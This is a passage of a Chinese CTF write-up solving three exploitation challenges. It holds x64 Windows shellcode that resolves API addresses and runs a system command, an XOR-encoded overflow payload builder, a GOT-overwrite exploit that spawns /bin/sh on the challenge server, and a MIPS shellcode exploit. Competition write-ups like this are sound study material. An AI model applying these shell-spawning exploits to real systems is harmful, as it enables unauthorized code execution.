xor rsi, rsi                           ; Clear RSI
mov esi, [r8 + 0x20]                   ; RSI = Offset namestable
add rsi, rbx                           ; RSI = Names table
xor rcx, rcx                           ; RCX = 0
mov r9, 0x41636f7250746547             ; GetProcA

Get_Function:

inc rcx                                ; Increment the ordinal
xor rax, rax                           ; RAX = 0
mov eax, [rsi + rcx * 4]               ; Get name offset
add rax, rbx                           ; Get function name
cmp [rax], r9                          ; GetProcA ?
jnz Get_Function
xor rsi, rsi                           ; RSI = 0
mov esi, [r8 + 0x24]                   ; ESI = Offset ordinals
add rsi, rbx                           ; RSI = Ordinals table
mov cx, [rsi + rcx * 2]                ; Number of function
xor rsi, rsi                           ; RSI = 0
mov esi, [r8 + 0x1c]                   ; Offset address table
add rsi, rbx                           ; ESI = Address table
xor rdx, rdx                           ; RDX = 0
mov edx, [rsi + rcx * 4]               ; EDX = Pointer(offset)
add rdx, rbx                           ; RDX = GetProcAddress
mov rdi, rdx                           ; Save GetProcAddress in RDI

mov ecx, 0x41797261                    ; aryA
push rcx                               ; Push on the stack
mov rcx, 0x7262694c64616f4c            ; LoadLibr
push rcx                               ; Push on stack
mov rdx, rsp                           ; LoadLibraryA
mov rcx, rbx                           ; kernel32.dll base address
sub rsp, 0x30
call rdi                               ; GetProcAddress
add rsp, 0x30
add rsp, 0x10                          ; Clean space for LoadLibrary string
mov rsi, rax                           ; LoadLibrary saved in RSI

 xor rax, rax
mov ax, 0x6c6c
push rax
mov rax, 0x642e74726376736d
push rax
mov rcx, rsp                           ; RCX = DLL name
sub rsp, 0x30                          ; Stack space
call rsi                               ; LoadLibrary
add rsp, 64
push rax                               ; DLL base on the stack

xor rax, rax
mov rax, 0x6d6574737973
push rax
mov rdx, rsp                           ; RDX = Function name
mov rcx, [rsp + 8]
sub rsp, 0x30                          ; Stack space
call rdi                               ; GetProcAddress
add rsp, 56
push rax                               ; Function on the stack

xor rax, rax
mov rax, 0x676e702e6761
push rax
mov rax, 0x6c66207472617473
push rax
push rsp

push r12
mov rcx, [RSP + 8]
sub rsp, 0x20                          ; Stack space
call [RSP + 64]
add rsp, 0x28
add RSP, 24
```

调试的时候发现开头sub RSP, 0x28的操作会把rsp干成非法值，考虑到没有影响便去掉了。

最终的exp：

```py
def xor_bytes(b1: bytes, b2: bytes) -> bytes:
    return bytes(a ^ b for a, b in zip(b1, b2))
def read_bytes_from_file(filename):
    byte_data = bytearray()
    with open(filename, 'rb') as file:
        while True:
            byte = file.read(1)
            if not byte:
                break
            byte_data.extend(byte)
    return bytes(byte_data)

shellcode=read_bytes_from_file("C:\\Users\\Lenovo1\\Desktop\\ShellcodeCompiler-master\\Release\\Shellcode.bin")[4:]
print(shellcode)
payload = shellcode.ljust(0x10000,b'a')
payload+=b'\xaf\x7f\xd0\x0e\xa6\xb1\x19\x3e\x06\xcc\x57\x4f\x6d\x10\xe2\x63'
payload+=b'\x00\x00\x00\x00\x00\x00\x00\x00'
payload+=xor_bytes(b'\xf2\xd3\x0f\x69\x73\x51\x16\x3f\x08\xf7\x67\x7d\xe5\x2a\x41\x3d',b"\xf2\x0f\x10\xc1\x48\x8d\x1d\x55\x4a\x02\x00\xe9\x8f\x0e\x00\x00")
payload+=b'\x01\x00\x00\x00\x00\x00\x00\x00'
payload+=xor_bytes(b'\x7e\x5b\xc5\xb5\xf7\x81\xfc\x85\x5e\x5f\x4d\x52\xcc\x74\xaa\x11',b"\x48\x83\xec\x58\x48\x89\xe6\xe9\x36\x62\x01\x00\x00\x00\x00\x53")
payload+=b'\x01\x00\x00\x00\x00\x00\x00\x00'
print(payload)
XORKEY = b'PJSK'
payload = bytearray(payload)

for i in range(len(payload)):
    payload[i] ^= XORKEY[i % len(XORKEY)]

with open("data.txt", "wb") as f:
    f.write(payload)
```

### 最后[#](#最后)

可惜赛后出的… …

![](./images/09.webp)

[点我下载 data.txt](data.txt)
[点我下载 game.exe.i64](game.exe.i64)

Windows反调试太恶心了… … … …

### Reference[#](#reference)

[Microsoft Learn](https://learn.microsoft.com/zh-cn/)
[通义千问](https://www.tongyi.com/)
[ShellcodeCompiler](https://github.com/NytroRST/ShellcodeCompiler)

## speedpwn 2[#](#speedpwn-2)

> 后面两题赛后闲着没事做着玩

拿got表走ogg直接拿shell

```python
# sudo sysctl -w kernel.randomize_va_space=0
from pwn import*
from Crypto.Util.number import long_to_bytes,bytes_to_long

context.log_level='debug'
context(arch='amd64',os='linux')
context.terminal=['tmux','splitw','-h']

ELFpath = './chall'
p=remote('speedpwn-2.chals.sekai.team',1337,ssl=True)
#p=process(['./ld-2.31.so', ELFpath], env={"LD_PRELOAD":'./libc-2.31.so'})
# p=process(ELFpath)
#elf=ELF(ELFpath)
#libc=ELF('./libc.so.6')

rut=lambda s :p.recvuntil(s,timeout=0.3)
ru=lambda s :p.recvuntil(s)
r=lambda n :p.recv(n)
sl=lambda s :p.sendline(s)
sls=lambda s :p.sendline(str(s))
sla=lambda con,s :p.sendlineafter(con,s)
sa=lambda con,s :p.sendafter(con,s)
ss=lambda s :p.send(str(s))
s=lambda s :p.send(s)
uu64=lambda data :u64(data.ljust(8,'\x00'))
it=lambda :p.interactive()
b=lambda :gdb.attach(p)
bp=lambda bkp:gdb.attach(p,'b *'+str(bkp))
get_leaked_libc = lambda :u64(ru(b'\x7f')[-6:].ljust(8,b'\x00'))

def ptrxor(pos,ptr):
    return p64((pos >> 12) ^ ptr)
def modif(x,y,data):
    sla("> ","p")
    sl(str(x)+" "+str(y)+" "+hex(data)[2:])
def remalloc(x,y):
    sla("> ","r")
    sl(str(x)+" "+str(y))
got=0x404000
remalloc(1,0x10)
remalloc(1,0x190)
modif(0,-0x1f0-0x20,0x30)
modif(0,-0x1f0-0x20+1,0x40)
modif(0,-0x1f0-0x20+2,0x40)
modif(0,-0x1f0-0x20+3,0x00)
# modif(0,0,)
remalloc(1,0x10)

#0x401408

modif(0,0,0xef)
modif(0,1,0x15)
modif(0,2,0x40)
modif(0,3,0x0)
modif(0,4,0x0)
modif(0,5,0x0)
modif(0,6,0x0)
modif(0,7,0x0)
# modif(0,8,0x0)
# 0x4040b8
modif(0,0+0x18,0xa4)
modif(0,1+0x18,0x14)
modif(0,2+0x18,0x40)
modif(0,3+0x18,0x0)
modif(0,4+0x18,0x0)
modif(0,5+0x18,0x0)
modif(0,6+0x18,0x0)
modif(0,7+0x18,0x0)
# modif(0,8+8,0x0)
sla("> ","r")

sl(str(1)+" "+str(0x404000))
# p.recv()
libc_base=u64(p.recv(6)+b'\x00\x00')-0x70f5266add30+0x70f526600000

sys=libc_base+0x58750
sl("p")
sl(str(0)+" "+str(0)+" "+hex(0xde)[2:])
modif(0,-0x30,sys&0xff)
modif(0,-0x30+1,(sys&0xff00)//0x100)
modif(0,-0x30+2,(sys&0xff0000)//0x10000)
modif(0,-0x30+3,(sys&0xff000000)//0x1000000)
modif(0,-0x30+4,(sys&0xff00000000)//0x100000000)
modif(0,-0x30+5,(sys&0xff0000000000)//0x10000000000)
# modif(0,-0x30+6,(sys&0xff00)//0x100)
# modif(0,-0x30+1,(sys&0xff00)//0x100)
sys=libc_base+0x58750
modif(0,0,sys&0xff)
modif(0,1,(sys&0xff00)//0x100)
modif(0,2,(sys&0xff0000)//0x10000)
modif(0,3,(sys&0xff000000)//0x1000000)
modif(0,4,(sys&0xff00000000)//0x100000000)
modif(0,5,(sys&0xff0000000000)//0x10000000000)
0x68732f6e

modif(0,0x100,0x2f)
modif(0,0x100+1,0x62)
modif(0,0x100+2,0x69)
modif(0,0x100+3,0x6e)
modif(0,0x100+4,0x2f)
modif(0,0x100+5,0x73)
modif(0,0x100+6,0x68)

# gdb.attach(p)
remalloc(0x404130,1)

print(hex(libc_base))

p.interactive()

# 0x583ec posix_spawn(rsp+0xc, "/bin/sh", 0, rbx, rsp+0x50, environ)
# constraints:
#   address rsp+0x68 is writable
#   rsp & 0xf == 0
#   rax == NULL || {"sh", rax, rip+0x17301e, r12, ...} is a valid argv
#   rbx == NULL || (u16)[rbx] == NULL

# 0x583f3 posix_spawn(rsp+0xc, "/bin/sh", 0, rbx, rsp+0x50, environ)
# constraints:
#   address rsp+0x68 is writable
#   rsp & 0xf == 0
#   rcx == NULL || {rcx, rax, rip+0x17301e, r12, ...} is a valid argv
#   rbx == NULL || (u16)[rbx] == NULL

# 0xef4ce execve("/bin/sh", rbp-0x50, r12)
# constraints:
#   address rbp-0x48 is writable
#   rbx == NULL || {"/bin/sh", rbx, NULL} is a valid argv
#   [r12] == NULL || r12 == NULL || r12 is a valid envp

# 0xef52b execve("/bin/sh", rbp-0x50, [rbp-0x78])
# constraints:
#   address rbp-0x50 is writable
#   rax == NULL || {"/bin/sh", rax, NULL} is a valid argv
#   [[rbp-0x78]] == NULL || [rbp-0x78] == NULL || [rbp-0x78] is a valid envp
```

## outdated[#](#outdated)

mipsr6el32架构ret2shellcode

坐牢找ld找了一天… …
网上都是r2的，apt的也都是r2的
最后用buildroot编译了一个mipsr6el32的rootfs才找到r6的

```python
# sudo sysctl -w kernel.randomize_va_space=0
from pwn import*
from Crypto.Util.number import long_to_bytes,bytes_to_long

context.log_level='debug'
context(arch='mips',os='linux')
context.terminal=['tmux','splitw','-h']

ELFpath = './outdated'
#p=remote(' ',)
#p=process(['./ld-2.31.so', ELFpath], env={"LD_PRELOAD":'./libc-2.31.so'})
p=process(["qemu-mipsel","-g","9999",ELFpath])
#elf=ELF(ELFpath)
#libc=ELF('./libc.so.6')

rut=lambda s :p.recvuntil(s,timeout=0.3)
ru=lambda s :p.recvuntil(s)
r=lambda n :p.recv(n)
sl=lambda s :p.sendline(s)
sls=lambda s :p.sendline(str(s))
sla=lambda con,s :p.sendlineafter(con,s)
sa=lambda con,s :p.sendafter(con,s)
ss=lambda s :p.send(str(s))
s=lambda s :p.send(s)
uu64=lambda data :u64(data.ljust(8,'\x00'))
it=lambda :p.interactive()
b=lambda :gdb.attach(p)
bp=lambda bkp:gdb.attach(p,'b *'+str(bkp))
get_leaked_libc = lambda :u64(ru(b'\x7f')[-6:].ljust(8,b'\x00'))

def ptrxor(pos,ptr):
    return p64((pos >> 12) ^ ptr)
p.recvuntil("0x")
addr=int(p.recv(8),16)-0x9d0+0x200C0
sla("o name your game",asm(shellcraft.sh())[:0x5f])
sla("Which level do you want to change?",str(((0x40-8-8)&0xffffffff)//2))
sla("What reward do you want to set for this level?",str(0xff))

p.interactive()
```

↑ 返回顶部
